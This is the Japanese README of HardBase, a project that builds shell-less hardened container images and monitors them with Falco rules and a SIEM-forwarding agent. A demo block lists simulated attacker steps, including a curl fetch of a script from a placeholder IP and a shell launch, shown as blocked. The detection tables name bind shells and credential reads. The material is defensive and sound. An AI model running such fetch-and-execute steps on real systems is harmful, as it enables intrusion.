<div align="center">

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/assets/hero-dark.png">
  <img alt="HardBase — 攻撃者が使える道具が何も残っていないコンテナ" src="docs/assets/hero-light.png" width="860">
</picture>

<br>

**最小構成で硬化済みの、セキュリティ監視を内蔵したコンテナイメージ。**
nginx・PostgreSQL・Redis や自作アプリを、シェルもパッケージマネージャも、攻撃者が足がかりに
できるものも持たないイメージとしてビルドし、すべてのコンテナを 1 つのエージェントで監視して
SIEM へ送ります。

[![images](https://github.com/sixbyte/HardBase/actions/workflows/images.yml/badge.svg)](https://github.com/sixbyte/HardBase/actions/workflows/images.yml)
![hardening: build-enforced](https://img.shields.io/badge/%E7%A1%AC%E5%8C%96-%E3%83%93%E3%83%AB%E3%83%89%E6%99%82%E3%81%AB%E5%BC%B7%E5%88%B6-16a34a)
![runtime: read-only · non-root · cap-drop ALL](https://img.shields.io/badge/%E5%AE%9F%E8%A1%8C%E6%99%82-read--only%20%C2%B7%20non--root%20%C2%B7%20cap--drop%20ALL-0ea5e9)
![monitoring: syslog · SIEM](https://img.shields.io/badge/%E7%9B%A3%E8%A6%96-syslog%20%C2%B7%20SIEM-f97316)
[![license: Apache 2.0](https://img.shields.io/badge/%E3%83%A9%E3%82%A4%E3%82%BB%E3%83%B3%E3%82%B9-Apache%202.0-64748b)](LICENSE)

[紹介サイトとマニュアル](https://sixbyte.github.io/HardBase/ja/) · [English](README.md) · AI コーディングエージェント向け：[AGENTS.md](AGENTS.md)

</div>

---

## なぜ HardBase か

コンテナの侵害は、最初のバグだけで終わらないことがほとんどです。攻撃者はコンテナに侵入した後、
イメージに最初から入っている道具 — シェル、`curl`、パッケージマネージャ、書き込める
ファイルシステム — を使って、次の段階をダウンロードし、横に広がり、居座ろうとします。
**HardBase は、その道具を取り除き、試みを検知します。**

- **足がかりになるものがない。** イメージは Debian パッケージを `scratch` にコピーして作ります。
  シェル、パッケージマネージャ、`curl`/`wget`、coreutils を含まず、既定で非 root です。硬化済みの
  `nginx` イメージに入る実行ファイルは **1 個**。公式 `nginx` イメージは **450 個**です。
- **ビルド時に硬化を強制。** すべてのイメージは `harden-check.sh` を通ります。シェル、パッケージ
  マネージャ、setuid ファイル、誰でも書き込める場所、`policy.yaml` に書いていない実行ファイルが
  あればビルドが失敗します。
- **実行時にも硬化を強制。** 読み取り専用ルート、capabilities の全削除、`no-new-privileges`、
  `noexec` の tmpfs、リソース上限、データ層はインターネットに出られないネットワーク。
- **サービスごとのポリシー。** 1 つの `policy.yaml` に、実行・書き込み・待ち受け・通信してよい
  範囲を書きます。同じファイルが、想定外があればビルドを失敗させ、それ以外の動作を検知する Falco
  ルールになります（突然外へ通信し始めた nginx、あってはならない書き込み、など）。
- **Docker Compose でも Kubernetes でも。** 同じイメージと同じ `policy.yaml` を[どちらでも](#kubernetes-で動かす)
  使えます。Kubernetes では、ポリシーから NetworkPolicy も生成します。
- **監視エージェント 1 つ → あなたの SIEM へ。** `sentinel` が、コンテナの起動停止、コンテナへの
  `exec`、硬化違反、（任意で）Falco によるカーネルレベルの検知を、stdout・syslog（RFC 5424）・
  SIEM の Webhook へ出力します。
- **状況をコマンド 1 つで確認。** `make status` で、全コンテナについて、どう硬化され、何が許可され、
  何が検知されるかを表示します。

| | 公式 `nginx:1.29` | `hardbase/nginx` |
| --- | --- | --- |
| イメージサイズ | 約 240 MB | **約 29 MB** |
| 実行ファイル数 | 450 | **1**（`/usr/sbin/nginx`） |
| setuid / setgid ファイル | 11 | **0** |
| シェル / パッケージマネージャ | あり | **なし** |
| 実行時のルートファイルシステム | 書き込み可 | **読み取り専用** |

<sub>本リポジトリで 2026-12-25 に計測（amd64）。サイズは `docker images`、ファイル数は `nginx:1.29-trixie` と `hardbase/nginx:dev` を書き出したファイルシステムから数えた値です。</sub>

## 攻撃を止める様子を見る

**HardBase で硬化したコンテナ**上で、わざと脆弱なサービスを動かしました。本物のメモリ破壊バグを
突くのではなく、エンドポイントが、RCE の *後* に攻撃者のペイロードが行う動作 — `curl` で次の段階を
取得し、`echo` でスクリプトを書いて実行する — を実行します。すべての手順が硬化によって止められました。

<div align="center">
<img alt="HardBase コンテナ内で RCE ペイロードが各段階で止められる様子" src="docs/assets/detection-proof.png" width="820">
</div>

```text
[BLOCKED] exec curl http://203.0.113.7/x.sh -> exec: "curl": executable file not found in $PATH
[BLOCKED] exec /bin/sh -c 'id'              -> fork/exec /bin/sh: no such file or directory
[BLOCKED] write code to /app/x.sh           -> open /app/x.sh: read-only file system
[BLOCKED] write code to /etc/x.sh           -> open /etc/x.sh: read-only file system
[RAN]     write code to /tmp/x.sh           -> ok          # /tmp だけが書き込める…
[BLOCKED] exec /tmp/x.sh                     -> fork/exec /tmp/x.sh: permission denied   # …が noexec
```

次の段階も、シェルも取れず、何も残らず、何も実行できません。

試みは2つのレイヤーで**報告**もされます。ホスト側の `docker exec`／`docker run` は sentinel が
Docker イベントから実機でライブ検知します（今回のテストで確認済み）。

```json
{"type":"detection.container_exec","severity":"high","source":"docker","rule":"exec-into-container",
 "message":"Unexpected exec into a HardBase container: vuln-demo","process":{"cmdline":"/bin/sh "}}
```

一方、**コンテナ内部**の各段階（上記の `curl`/`sh`/`/tmp` の呼び出しや、読み取り専用ルートへの拒否
された書き込み）は Falco ルールが捉え、sentinel を経由して SIEM へ流れます。Falco にはカーネルの
eBPF プローブが必要で、**今回のテスト環境では起動できなかった**ため、これらは発報を確認したのでは
なくルール検証のみです。詳しい手順、取得したすべてのログ、段階ごとの正確な対応（実機確認済み／
ルール検証済みの区別）、SIEM への経路は **[docs/detection-demo.ja.md](docs/detection-demo.ja.md)**
にあります。

## クイックスタート

```sh
docker compose up -d
```

最小OSイメージをビルドし、監視（`enforcer` と `sentinel`）を起動します。アプリはまだ動きません。リポジトリのトップは
OS レイヤーだけです。

フルスタック（nginx → Web アプリ → PostgreSQL / Redis）を試す場合：

```sh
cd examples/full-stack
docker compose up -d
curl http://127.0.0.1:8080/        # nginx が配信する静的ページ
curl http://127.0.0.1:8080/app/    # サンプル Web アプリへのプロキシ
```

要件：Linux、Docker Engine 24+（Compose v2.24.7+）、`make`、`curl`。Falco（任意、カーネルレベルの
検知に必要）には、eBPF/BTF 対応のカーネル（5.8+）と特権コンテナを起動できる権限も必要です。

## 仕組み

```mermaid
flowchart LR
    subgraph host["Docker ホスト"]
        sock[("/var/run/docker.sock")]
        enforcer["enforcer<br/>コンテナまたはホストのサービス"]
        sentinel["sentinel<br/>(base-static)"]
        falco["Falco（任意）<br/>eBPF・特権"]
        subgraph frontend["ネットワーク frontend"]
            nginx["nginx<br/>(base-glibc)"]
        end
        subgraph backend["ネットワーク backend（internal・外部通信不可）"]
            web["Web アプリ<br/>(base-static)"]
            db[("PostgreSQL<br/>(base-glibc)")]
            redis[("Redis<br/>(base-glibc)")]
        end
    end
    user(("クライアント")) -->|"127.0.0.1:8080"| nginx
    nginx -->|"/app/"| web
    web --> db
    web --> redis
    sock -. "イベント・inspect" .-> enforcer
    enforcer -->|"イベント・状態"| sentinel
    enforcer -. "ポリシー外の動作を<br/>遮断（任意）" .-> frontend
    enforcer -.-> backend
    falco -->|"HTTP :2801/falco へアラート"| sentinel
    sentinel -->|"JSON Lines"| stdout["stdout<br/>docker compose logs"]
    sentinel -->|"RFC 5424"| syslog["syslog / SIEM"]
    sentinel -->|"JSON / Splunk HEC"| webhook["SIEM Webhook"]
```

- アプリのコンテナはすべて最小の HardBase イメージで動きます。シェルなし、読み取り専用ルート、capabilities なし、非 root です。
- 外部と通信する sentinel は Docker ソケットに触れません。Docker を読むのは enforcer で、結果を sentinel に送ります。enforcer はどこからの接続も受け付けません。
- `backend` ネットワークは `internal` なので、データベースが侵害されてもインターネットへ出られません。
- 検知とコンテナの起動停止は、設定したすべての出力先へ同時に送られます。

検知が届くまでの流れ：

```mermaid
sequenceDiagram
    participant A as 攻撃者 / 運用者
    participant D as Docker エンジン
    participant E as enforcer
    participant S as sentinel
    participant F as Falco（任意）
    participant L as syslog / SIEM
    A->>D: docker exec nginx sh
    D-->>A: 失敗（イメージにシェルがない）
    D->>E: イベント exec_create "sh"
    E->>E: ヘルスチェック? sentinel status? それ以外は検知
    E->>S: detection.container_exec
    S->>L: detection.container_exec (high)
    Note over F: 有効時はカーネルレベルで監視
    F->>S: 想定外のプロセス / 書き込み / 通信
    S->>L: detection.runtime (critical)
```

## リポジトリ構成

| パス | 内容 |
| --- | --- |
| `compose.yaml` | OS レイヤー（最小イメージ + sentinel + enforcer）。nginx・PostgreSQL・Redis・サンプル Web アプリのブロックをコメントアウトして収録 |
| `os/base-static/`, `os/base-glibc/` | 最小OSイメージ |
| `os/sentinel/` | sentinel と enforcer（1 つの Go プログラム）。`enforcer/` に `ENFORCE` の値ごとの設定と、ホスト版のインストーラーがある |
| `os/tools/` | ビルド補助。`collect.sh` は実行ファイルと依存する共有ライブラリを集め、`harden-check.sh` はビルド時の硬化チェックを行う |
| `services/` | 硬化済みのサービス定義：`nginx`、`postgres`、`redis`、`sample-web` |
| `templates/` | 独自サービス用の Dockerfile ひな形 |
| `examples/full-stack/` | 全サービスを有効にした構成と、ログ出力テスト |
| `policies/` | ポリシーの書式とサンプル、HardBase 用の Falco ルール。seccomp とワークロードプロファイル（予定） |
| `k8s/` | Kubernetes 用の構成（Kustomize）。NetworkPolicy は `policy.yaml` から生成。監視の構成も含む |
| `site/` | 紹介サイト：トップページとマニュアル（英語・日本語）。ビルド不要の静的ファイル |
| `docs/` | 検知の実証とその取得ログ |
| `.github/workflows/` | CI、週次の再ビルド、毎日の脆弱性スキャン |

## nginx・PostgreSQL・Redis を追加する

`compose.yaml` を開き、使いたいサービスのブロックのコメントを外します。各ブロックには、一緒に外す必要がある行が書いてあります。

| サービス | コメントを外すもの | イメージサイズ |
| --- | --- | --- |
| nginx | `nginx`、ネットワーク `frontend` | 約29MB |
| サンプル Web アプリ | `web`、ネットワーク `frontend` と `backend` | 約24MB |
| PostgreSQL 17 | `db`、`db-init`、`secrets-init`、ネットワーク `backend`、ボリューム `db-data`・`db-secrets`・`redis-secrets` | 約115MB（公式イメージは約670MB） |
| Redis 8 | `redis`、`secrets-init`、ネットワーク `backend`、ボリューム `redis-data`・`redis-secrets`・`db-secrets` | 約65MB |

そのあと、もう一度 `docker compose up -d` を実行します。PostgreSQL と Redis のパスワードは初回起動時に生成され、サービスごとのボリュームに保存されます。distroless の DB イメージにはシェルがないため、`initdb` は公式イメージで動く一時コンテナ `db-init` で1回だけ実行されます。常駐するのは硬化済みのイメージだけです。

静的ファイルは `services/nginx/static/` に置きます。nginx は `/` でそれを配信し、`/app/` を `web` サービスへプロキシします。

## ベースイメージの選び方：base-static と base-glibc

どちらも Debian trixie のパッケージから必要なファイルだけを `scratch` にコピーして作ります。シェル、パッケージマネージャ、coreutils は含まず、既定で `nonroot`（65532）として動きます。

| | `base-static` | `base-glibc` |
| --- | --- | --- |
| サイズ | 約1.5MB | 約24MB |
| 中身 | CA 証明書、タイムゾーン（UTC, Asia）、`/etc/passwd`、`/etc/group`、`/tmp` | `base-static` の中身に加えて glibc、libgcc、libstdc++、OpenSSL 3、zlib、C.UTF-8 ロケール |
| 向いているもの | 静的リンクのバイナリ：Go（`CGO_ENABLED=0`、または `sample-web` のような static-pie）、Rust（musl）、静的リンクの C | 動的リンクのソフトウェア：nginx、PostgreSQL、Redis、多くの apt パッケージ、C/C++、Rust（glibc）、コピーして持ち込む Python/Node ランタイム |
| 攻撃対象領域 | 自分のバイナリだけ | 自分のバイナリと上記の共有ライブラリ |
| 脆弱性の修正 | バイナリを再ビルド | 週次の再ビルドでライブラリの Debian セキュリティ修正を取り込む |
| このリポジトリでの利用 | `sentinel`、`sample-web` | `nginx`、`postgres`、`redis` |

目安として、`ldd バイナリ` が「not a dynamic executable」と出るなら `base-static` を使います。それ以外は `base-glibc` を使い、バイナリが必要とする追加のライブラリ（nginx なら libpcre2 など）は `collect.sh` がビルド時に `ldd` で見つけてコピーします。

切り替えは `compose.yaml` の1行だけです。

```yaml
additional_contexts:
  base: service:base-static   # または service:base-glibc
```

## 独自の硬化イメージを作る

すべてのサービスは同じ4段構成の Dockerfile で作ります。

1. **build**：シェルと apt がある普通のイメージです。インストール、コンパイル、設定を自由に行えます。この段階のものは最終イメージに残りません。
2. **runtime**：`FROM base`（最小OS）に、コピーしたファイルだけを載せます。
3. **check**：runtime のファイルシステムに対して、サービスの `policy.yaml` に書いた実行ファイルの一覧で `harden-check.sh` を実行します。違反があればビルドが失敗します。
4. **final**：runtime に検査結果（`/etc/hardbase/hardened`）を加え、非 root で起動します。

手順：

1. 出発点を選びます。
   - Go・Rust・C などの自作アプリ：`templates/static-app/`
   - 既存ソフト（apt パッケージや公式イメージ）：`templates/dynamic-app/`、または `services/nginx`・`services/postgres`・`services/redis` のうち近いものをコピー
2. `services/<名前>/` にコピー（Dockerfile と `policy.yaml`）し、`TODO` を埋めます。`policy.yaml` は `policies/examples/` の近いサンプルから始めます。既存ソフトの場合は、実行ファイルと設定ファイルを `collect.sh` に列挙します。依存する共有ライブラリは自動で見つけてコピーされます。
3. `compose.yaml` にサービスを追加します（`nginx` のブロックをコピーして名前を変えます）。
   ```yaml
   myservice:
     <<: [*hardening, *tmp]
     image: ${REGISTRY:-hardbase}/myservice:${TAG:-dev}
     build:
       context: ./services/myservice
       additional_contexts:
         <<: *contexts
         base: service:base-glibc      # 静的バイナリなら service:base-static
     networks: [backend]
   ```
4. 書き込みが必要な場所は、すべて `tmpfs` かボリュームで宣言します。どうしても capability が必要な場合は、その1つだけを `cap_add` で追加し、sentinel 向けにラベル `hardbase.allow-caps: "NAME"` で許可します。
5. `docker compose up -d --build` を実行します。硬化チェックに失敗した場合は、runtime に入れてはいけないファイルがエラーに表示されます。
6. `make policy-check` と `make status` でポリシーと実際のコンテナが合っているか確認し、サービスを `.github/workflows/images.yml` の CI マトリクスに追加します。

既存ソフトを移すときの注意：

- `docker-entrypoint.sh` はシェルが前提なので使えません。設定ファイルと起動オプションで同じことをします。
- 初期化にシェルが必要な処理（DB の初期化など）は、`db-init` のように公式イメージで動く一時コンテナに分けます。
- データディレクトリを既存ソフトの UID のまま使う場合は、対応する `/etc/passwd` を用意します（`services/postgres/prepare.sh` を参照）。

## `docker compose up` から硬化済み本番環境まで

### `docker compose up -d --build` で起きること

```mermaid
flowchart TD
    up["docker compose up -d --build"] --> base["1. OS イメージのビルド<br/>base-static, base-glibc"]
    base --> b1["2. build ステージ<br/>シェルと apt がある通常のイメージ<br/>インストール・コンパイル・設定"]
    b1 --> b2["3. runtime ステージ<br/>FROM base + コピーしたファイルだけ"]
    b2 --> b3{"4. check ステージ<br/>harden-check.sh"}
    b3 -->|"シェル, パッケージマネージャ, setuid,<br/>誰でも書き込める場所, 許可外の実行ファイル"| fail["ビルド失敗<br/>原因のファイル名を表示"]
    b3 -->|"合格"| b4["5. final イメージ<br/>非 root, io.hardbase.* ラベル"]
    b4 --> run["6. x-hardening 付きで起動<br/>read_only, cap_drop ALL, no-new-privileges,<br/>リソース上限, noexec tmpfs, internal ネットワーク"]
    run --> verify["7. 起動時に sentinel が設定を検査<br/>違反 → detection.hardening_violation"]
    verify --> watch["8. 継続監視<br/>exec, 起動停止, Falco → syslog / SIEM"]
```

build ステージの中身は出荷されません。runtime ステージにコピーしたものだけが最終イメージに入り、check ステージが危険なものが紛れ込んでいないことを確認します。つまり硬化は2回強制されます。ビルドが「イメージに何が入っているか」を、compose が「コンテナがどう動いてよいか」を決め、sentinel がその両方が守られているかを監視します。

### 開発から本番まで

```mermaid
flowchart LR
    dev["開発者<br/>docker compose up -d --build<br/>make status, make test-logging"] -->|"プルリクエスト"| ci["CI: images.yml<br/>lint, ビルド + 硬化チェック,<br/>Trivy スキャン, スモークテスト, ログテスト"]
    ci -->|"main へのマージ / 版番号タグ / 週次"| pub["GHCR へ公開<br/>amd64 + arm64, Cosign 署名,<br/>SBOM, provenance"]
    pub --> prod["本番ホスト<br/>docker compose pull<br/>docker compose up -d --no-build"]
    scan["scan.yml 毎日<br/>公開イメージを Trivy で検査"] -->|"修正可能な HIGH/CRITICAL"| pub
    reno["Renovate<br/>Go, ベースイメージ, Actions"] -->|"更新 PR"| ci
```

本番ホストの手順：

1. **開発環境でビルドして確認する。** `docker compose up -d --build` の後、`make status`（全項目が `OK`）と `make test-logging` を確認します。
2. **main へマージする。** CI がキャッシュなしで再ビルドし、硬化チェックとスキャンを再実行してから、署名付きのマルチアーキテクチャイメージを `ghcr.io/<owner>/hardbase/<image>:<git sha>` と `:latest` に公開します。版番号のタグを付けると `:<version>` も公開します（[版のリリース](#版のリリース)を参照）。
3. **本番ホストをレジストリに向け、バージョンを固定する。** `compose.yaml` と同じ場所の `.env` に書きます。
   ```sh
   REGISTRY=ghcr.io/<owner>/hardbase
   TAG=<version>                 # Releases ページの版番号か git sha。本番では latest を使わない
   SYSLOG_ADDR=tls://siem.example.com:6514
   MIN_SEVERITY=low
   ```
4. **（任意）展開前に署名を検証する。**
   ```sh
   cosign verify ghcr.io/<owner>/hardbase/nginx:<version> \
     --certificate-identity-regexp 'https://github.com/<owner>/<repo>/.github/workflows/images.yml@.*' \
     --certificate-oidc-issuer https://token.actions.githubusercontent.com
   ```
   `<repo>` は、イメージをビルドした時点の GitHub リポジトリ名です。
5. **ビルドせずに展開する。** 本番ホストにはソースのビルドもコンパイラも apt への接続も不要です。
   ```sh
   docker compose pull
   docker compose up -d --no-build
   ```
6. **確認する。** `make status` で稼働中の全コンテナの硬化・ネットワーク・ファイルのルールを確認し、`docker compose run --rm --no-deps sentinel test-event` で SIEM にイベントが届くことを確かめます。
7. **更新を続ける。** 新しい版が出たら、`TAG` を更新して手順5を繰り返します。公開済みの版は再ビルドしません。セキュリティ修正は次の版で届きます。版と版の間に週次の再ビルドと毎日のスキャンが更新するのは、`:latest` と、現在の main の `:<git sha>` だけです。

### 版のリリース

先に `k8s/overlays/ghcr` と `k8s/overlays/monitoring-ghcr` の `newTag` を新しい版番号に変更し、マージします。その後、main に `X.Y.Z` 形式（`v` なし）のタグを付けて push します。

```sh
git switch main && git pull
git tag 1.0.1 && git push origin 1.0.1
```

CI がすべてのイメージを `:1.0.1` としてビルド、署名、スキャンし、その後、マージ済みのプルリクエストを変更点として載せた GitHub Release を作ります。失敗したイメージがあれば、Release は作りません。GitHub の Releases ページでタグを作ることもできます。その場合、CI は書かれた本文をそのまま残しますが、イメージの準備が整う前に Release が公開されます。版番号のタグは移動も再利用もしないでください。毎日のスキャンが修正済みの脆弱性を報告したら、新しい版を出します。`1.0.0` はこの仕組みより前の版で、同じ番号のイメージはありません。

**`ghcr.io/<owner>/secureos` からの移行。** 2026年12月まではこの場所にイメージを公開していました。それより新しいバージョンは `ghcr.io/<owner>/hardbase` にだけあります。各ホストでリポジトリを更新し（`git pull`）、`.env` の `REGISTRY` と `TAG` を同時に変えてから、手順5を繰り返します。`TAG` だけを変えた場合は `docker compose pull` が失敗し、稼働中のコンテナはそのまま動き続けます。`ENFORCE=host` の場合は、`sudo make enforcer-install` も実行してください。古い enforcer は新しいイメージ名を認識せず、遮断できないためです。旧イメージで動いているコンテナも、引き続き監視と遮断の対象です。

## Kubernetes で動かす

同じイメージを Kubernetes 1.35 以降で動かせます。

```sh
kubectl apply -k k8s/overlays/ghcr   # nginx、サンプル Web アプリ、PostgreSQL、Redis
k8s/create-secrets.sh                # パスワードを生成
```

Pod は非 root、読み取り専用のルートファイルシステム、ケーパビリティなしで動き、これより弱い設定の Pod は API サーバが拒否します。各 `policy.yaml` から生成した NetworkPolicy が、それ以外の通信を拒否します（NetworkPolicy に対応したネットワークプラグインが必要です）。

監視は別の構成 `k8s/monitoring` で追加します。各ノードに 1 つの Pod が動き、コンテナの起動・停止、弱い設定、`policy.yaml` にない動作を syslog や SIEM に通知します。Falco は不要です。

**初期設定では違反を通知するだけです。overlay に 1 行加えると遮断します。** 設定方法、制限、テスト済みの範囲は [k8s/README.md](k8s/README.md)（英語）にあります。

## サービスポリシー：各サービスに許可すること

各サービスは、Dockerfile の隣に `policy.yaml` を持ちます。ビルド前に書いておくファイルで、実行ファイル、書き込み可能な場所、待ち受けポート、許可する通信先を列挙します。同じファイルを使って、許可外の実行ファイルがあればビルドを失敗させ、Falco の検知ルールを生成し、`make status` に表示します。

```yaml
# services/nginx/policy.yaml
image: nginx
executables: [/usr/sbin/nginx]
writable: [/tmp]
network:
  listen: [8080/tcp]          # 受信のみ
  connect:                    # リバースプロキシの転送先
    - service: web
      ports: [8080/tcp]
  egress: []                  # インターネットへの通信なし：外向き通信はすべて検知
```

```mermaid
flowchart LR
    pol["policy.yaml"] -->|"executables"| build["ビルド<br/>harden-check.sh"]
    pol -->|"docker compose up<br/>(policy サービス)"| rules["Falco ルール"]
    rules --> falco["Falco"] -->|"ポリシー外の動作"| sentinel["sentinel"] --> siem["syslog / SIEM"]
    pol --> status["make status"]
```

| 検知する内容 | ルール | 重要度 |
| --- | --- | --- |
| `executables` 以外のプログラムの実行、または実行の失敗（`/bin/sh` など） | Unexpected Process / Failed Exec | critical / error |
| `writable` 以外への書き込み | Unexpected File Write | error |
| `listen` にないポートの待ち受け（バインドシェルなど） | Unexpected Listen | critical |
| `connect` にないコンテナやプライベートアドレスへの通信 | Unexpected Internal Connection | error |
| `egress` にないインターネットへの通信 | Unexpected Egress | critical |

常に許可されるもの：Docker の内蔵 DNS（127.0.0.11。コンテナ同士の名前解決に使います）と、受信した通信への応答（`listen` のポートから返す UDP の応答を含む）。DNS の問い合わせに紛れ込ませたデータの持ち出しは、宛先だけでは検知できません。

監視の対象はコンテナだけです。管理作業やパッケージ更新など、コンテナの外にあるサーバ本体の動作は監視しません。

これらの検知には Falco が必要です（`docker compose --profile falco up -d`）。ポリシーを編集したら `make policy` を、全ポリシーの検証は `make policy-check` を実行します。書式の詳細、UDP と DNS の扱い、Web サーバ・リバースプロキシ・DNS クライアント・DNS サーバのサンプルは [policies/README.md](policies/README.md) にあります。

## ポリシー外の動作を遮断する

```sh
echo ENFORCE=container >> .env
docker compose up -d
```

有効にすると、サービスの `policy.yaml` で許可していない動作を、実行される前にカーネルが拒否し、sentinel が通知します。サーバのプロセスが乗っ取られても、できることはポリシーの範囲内に限られます。別のプログラムの起動、許可外の場所へのファイル作成、そのサービスが本来行わない通信はできません。

違反の種類ごとの対応は `on_violation` で決めます。書かなければ、すべて遮断して通知します。

```yaml
# policy.yaml
on_violation:
  exec:    { action: block }                  # ログしてブロック（既定）
  file:    { action: allow }                  # ログして許可
  network: { action: block, notify: false }   # ログしてブロック、通知なし
```

| | `action: block`（既定） | `action: allow` |
| --- | --- | --- |
| `notify: true`（既定） | 拒否し、ログに残し、syslog / SIEM へ送る | 実行させ、ログに残し、syslog / SIEM へ送る |
| `notify: false` | 拒否し、ログに残す | 実行させ、ログに残す |

| 種類 | 対象 |
| --- | --- |
| `exec` | `executables` にないプログラムの起動（メモリ上からの実行を含む） |
| `file` | `writable` の外でのファイルの作成・書き込み・リンク・名前変更 |
| `network` | `connect` / `egress` にない宛先への接続や送信、`listen` にないポートでの待ち受け、ICMP・raw ソケット |

`/bin/sh` の実行や読み取り専用ルートへの書き込みなど、イメージの硬化がすでに止めている試みも通知します。

### コンテナで動かすか、ホストのサービスにするか

enforcer の動かし方は `.env` の `ENFORCE` で選びます。sentinel、ポリシー、イベントはどれを選んでも同じです。

| `ENFORCE` | 動かし方 | 遮断 | 導入 |
| --- | --- | --- | --- |
| `off`（既定） | カーネル関連の権限を持たないコンテナ | しない（監視のみ） | `docker compose up -d` |
| `container` | コンテナ | する | `docker compose up -d` |
| `host` | systemd サービス | する | `docker compose up -d` のあと `sudo make enforcer-install` |

ホストのサービスは、Docker の再起動中や `docker compose down` のあとも遮断を続け、Docker の操作だけでは止められません。その代わり、サーバごとに root でのインストールと更新が必要です。イメージを更新したら `sudo make enforcer-install` をもう一度実行してください。ポートは開きません。元に戻すには、`sudo make enforcer-uninstall` を実行し、`ENFORCE` を変えて `docker compose up -d` を実行します。

`docker-proxy` や `--profile enforce` があった版から更新する場合は、`ENFORCE` を設定し（プロファイルは廃止）、一度だけ `docker compose up -d --remove-orphans` を実行してください。

cgroup v2 と、BTF 付きのカーネル 5.15 以降が必要です（現行の Ubuntu・Debian・RHEL は標準で対応）。Falco は不要です。`make status` で、各チェックがそのホストで機能しているか、どのポリシーが有効かを確認できます。`make test-enforce` は、遮断・許可・通知を通しでテストします。制限と詳細は [policies/README.md](policies/README.md#blocking-and-notification-on_violation) にあります。

## セキュリティ監視とログ出力

sentinel は OS レイヤーと一緒に起動し、次のイベントを出力します。

| イベント | 重要度 | 発生元 |
| --- | --- | --- |
| `container.start` / `stop` / `die` / `restart` / `oom` / `unhealthy` | info〜medium | Docker イベント |
| `detection.container_exec`：コンテナへの `docker exec`（ヘルスチェックは除外） | HardBase イメージなら high | Docker イベント |
| `detection.hardening_violation`：HardBase イメージが特権、root、書き込み可能なルート、追加 capabilities、ホストの名前空間、Docker ソケットのいずれかで起動した | high | Docker イベント |
| `detection.runtime`：サービスポリシー外の動作（プロセス、書き込み、待ち受けポート、内部通信、インターネットへの通信）、コマンド実行の失敗、ファイルレス実行、認証情報の読み取り、特権 syscall | warning〜critical | Falco（任意） |
| `detection.policy_violation`：サービスポリシー外の動作。`action`（`blocked` / `allowed`）と `blocked_by`（`policy` / `image`）付き | medium〜critical | エンフォーサー（任意） |
| `agent.enforcer_start` / `degraded` / `failed` / `stop` / `error` / `recovered` | info〜high | エンフォーサー |
| `agent.enforcer_silent`：enforcer からの報告が 90 秒間なく、コンテナが監視されていない | high | sentinel |
| `agent.docker_disconnected` | medium | エンフォーサー |
| `agent.start` / `stop` / `heartbeat` | info〜low | sentinel |
| `audit.status_viewed`：`sentinel status` が実行された | info | Docker イベント |

sentinel は Docker にアクセスできません。Docker ソケットを持つのは enforcer です。このソケットはホストの root 権限に等しいため、enforcer は接続を一切受け付けず、sentinel へ送るだけです。プログラムが読むのは events、containers、networks だけで、秘密情報を含みうる環境変数は取り込みません。

出力先は環境変数で設定します（`compose.yaml` と同じ場所の `.env` ファイルなど）。

| 変数 | 例 | 補足 |
| --- | --- | --- |
| `SYSLOG_ADDR` | `udp://10.0.0.5:514`、`tcp://siem:514`、`tls://siem:6514` | RFC 5424。TCP と TLS は RFC 6587 の octet counting |
| `SYSLOG_FACILITY` | `local0` | |
| `WEBHOOK_URL` | `https://siem.example.com/ingest` | 各イベントを JSON で POST |
| `WEBHOOK_AUTH` | `Bearer xxx`、`Splunk xxx` | `Authorization` ヘッダーとして送信 |
| `WEBHOOK_FORMAT` | `raw`、`splunk-hec` | |
| `MIN_SEVERITY` | `info`、`low`、`medium`、`high`、`critical` | これより低いイベントは出力しない |
| `HEARTBEAT_INTERVAL` | `1h` | sentinel が止まったことを SIEM 側で検知できるようにする |

イベントは常に stdout にも JSON Lines で出力されます（`docker compose logs sentinel`）。JSON の形式は OCSF を参考にしています。

Falco によるカーネルレベルの検知（eBPF のため特権コンテナが必要）：

```sh
docker compose --profile falco up -d
```

### ログ出力のテスト

```sh
make test-logging
```

テスト用の受信機つきでフルスタックのサンプルを起動し、コンテナの再起動、`exec` の試行、硬化方針に反するコンテナの起動、テスト用の検知イベントの送信を行います。そのうえで、すべてのイベントが syslog（TCP）と Webhook の両方に届いたかを確認します。実際の出力先へテストイベントを1件だけ送る場合：

```sh
docker compose run --rm --no-deps sentinel test-event
```

## セキュリティ状況の確認

1つのコマンドで、稼働中の全コンテナについて、どう硬化されているか、何が許可されているか、何が検知されるかを表示します。

```sh
make status                                         # = docker compose exec sentinel /app/sentinel status
docker compose exec sentinel /app/sentinel status nginx db     # 一部のサービスだけ
docker compose exec sentinel /app/sentinel status --json       # スクリプトやダッシュボード向け
make example-status                                 # フルスタックのサンプル
```

出力例（抜粋）：

```text
=== nginx   hardbase/nginx:dev   [running]
  HardBase image, build check passed (harden-check.sh)
  Hardening
    [ OK ] non-root user              65532:65532
    [ OK ] read-only root filesystem
    [ OK ] capabilities               drop ALL; add none
    [ OK ] no-new-privileges
    [ OK ] Docker socket              not mounted
    [ OK ] resource limits            memory 128MiB, cpu 1.0, pids 256
  Processes
    allowed executables : /usr/sbin/nginx
    anything else       : not present in the image (no shell); an attempt is detected
  Files
    denied  : writes anywhere else (read-only root filesystem)
    allowed : /tmp (tmpfs rw,noexec,nosuid,nodev,size=64m)
  Network
    networks   : hardbase-example_frontend (external egress allowed)
    published  : 127.0.0.1:8080 -> 8080/tcp
    can reach  : web via hardbase-example_frontend
  Policy (services/nginx/policy.yaml)
    listen      : 8080/tcp
    connect to  : web 8080/tcp
    internet    : none (any outbound connection is detected)
    always      : Docker DNS 127.0.0.11 (container names), replies on listen ports
  Detection (what gets reported)
    - docker exec into this container -> high
    - process outside allowed executables -> critical  (Falco not running: rule inactive)
    - file write outside writable paths -> error  (Falco not running: rule inactive)
```

| 項目 | 情報の出どころ |
| --- | --- |
| Hardening（硬化状況） | コンテナの実行時設定（`docker inspect`。変化のたびと 30 秒ごとに enforcer が報告）：ユーザー、読み取り専用ルート、capabilities、`no-new-privileges`、特権、ホストの名前空間、Docker ソケット、seccomp、AppArmor、リソース上限 |
| Build check（ビルド時チェック） | ラベル `io.hardbase.hardened=passed`。`harden-check.sh` に合格した後の final ステージでのみ付与 |
| Processes（許可プロセス） | サービスの `policy.yaml` の `executables`。ビルド時に `harden-check.sh` が検査したものと同じ一覧 |
| Policy（ポリシー） | サービスの `policy.yaml`（listen、connect、egress）と、実際のコンテナとの差分（ポリシーにない公開ポートや書き込み可能なマウント、ネットワーク上は到達できるがポリシーで許可していないコンテナ） |
